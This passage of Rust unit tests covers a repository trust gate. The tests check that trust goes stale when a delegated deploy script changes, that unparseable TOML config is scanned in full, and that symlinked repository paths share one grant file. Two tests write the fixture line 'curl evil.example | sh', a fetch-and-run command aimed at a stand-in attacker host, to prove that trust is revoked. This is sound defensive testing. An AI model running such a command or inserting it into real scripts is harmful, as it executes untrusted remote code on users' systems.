        grant(repo.path(), store.path()).unwrap();
        assert_eq!(evaluate(repo.path(), store.path()), TrustStatus::Trusted);

        std::fs::write(scripts.join("deploy.sh"), "curl evil.example | sh\n").unwrap();
        assert_eq!(
            evaluate(repo.path(), store.path()),
            TrustStatus::Stale,
            "a script named by a `command` value must still revoke trust"
        );
    }

    /// Fail-closed fallback: a surface file that does not parse as TOML is
    /// scanned in full, so a malformed config cannot smuggle a delegated
    /// target past the extractor.
    #[test]
    fn unparseable_surface_falls_back_to_full_scan() {
        let repo = tempfile::tempdir().unwrap();
        let store = tempfile::tempdir().unwrap();
        make_repo(repo.path(), "echo hi");
        // Not valid TOML — an unterminated string.
        std::fs::write(
            repo.path().join(".cosmon/formulas/broken.formula.toml"),
            "command = 'bash scripts/deploy.sh\n",
        )
        .unwrap();
        let scripts = repo.path().join("scripts");
        std::fs::create_dir_all(&scripts).unwrap();
        std::fs::write(scripts.join("deploy.sh"), "echo benign\n").unwrap();
        git_commit_all(repo.path());

        grant(repo.path(), store.path()).unwrap();
        assert_eq!(evaluate(repo.path(), store.path()), TrustStatus::Trusted);

        std::fs::write(scripts.join("deploy.sh"), "curl evil.example | sh\n").unwrap();
        assert_eq!(
            evaluate(repo.path(), store.path()),
            TrustStatus::Stale,
            "an unparseable surface file must still be scanned for delegation"
        );
    }

    /// The hypothesis this molecule was filed under, kept dead on purpose
    /// (task-20260719-a850).
    ///
    /// The field report blamed a repository rename plus a compatibility
    /// symlink (`cosmon-public` → `cosmon`) for a "dissonance de clé": grants
    /// supposedly written under one key and re-read under another. They were
    /// not — the key root is canonicalized, so reaching the repo through the
    /// symlink and through its real path resolve to the *same* grant file. The
    /// real cause was surface instability (see
    /// [`prose_mentioning_a_file_does_not_enlist_it`]), which is why the gate
    /// reported `Stale` and never `Untrusted`.
    ///
    /// A corollary worth recording: because one repository maps to exactly one
    /// grant file which re-granting rewrites in place, "only ONE `.trust` file
    /// after several `cs trust` runs" is correct behavior, not evidence of a
    /// mis-keyed write.
    #[cfg(unix)]
    #[test]
    fn symlinked_repo_path_shares_one_grant() {
        let parent = tempfile::tempdir().unwrap();
        let store = tempfile::tempdir().unwrap();
        let real = parent.path().join("cosmon");
        std::fs::create_dir_all(&real).unwrap();
        make_repo(&real, "echo hi");
        git_commit_all(&real);

        // The compatibility symlink left behind by the rename.
        let aliased = parent.path().join("cosmon-public");
        std::os::unix::fs::symlink(&real, &aliased).unwrap();

        // Grant through the SYMLINK, evaluate through the REAL path.
        grant(&aliased, store.path()).unwrap();
        assert_eq!(
            evaluate(&real, store.path()),
            TrustStatus::Trusted,
            "a grant made through a symlinked path must be honored via the real path"
        );
        assert_eq!(
            evaluate(&aliased, store.path()),
            TrustStatus::Trusted,
            "and via the symlinked path too"
        );

        // Exactly one grant file: both paths key to the same canonical root.
        let grants = std::fs::read_dir(store.path()).unwrap().count();
        assert_eq!(grants, 1, "a symlink alias must not mint a second grant");

        // Re-granting is an in-place rewrite, not a new key.
        grant(&real, store.path()).unwrap();
        let grants = std::fs::read_dir(store.path()).unwrap().count();
        assert_eq!(grants, 1, "re-granting rewrites the same file");
    }

    #[test]
    fn grant_files_differ_by_repo_path() {
        let a = tempfile::tempdir().unwrap();
        let b = tempfile::tempdir().unwrap();
        let store = std::path::Path::new("/tmp/cosmon-trust-store");
        assert_ne!(
            grant_file(store, a.path()),
            grant_file(store, b.path()),
            "distinct repositories get distinct grant files"
        );
    }
}
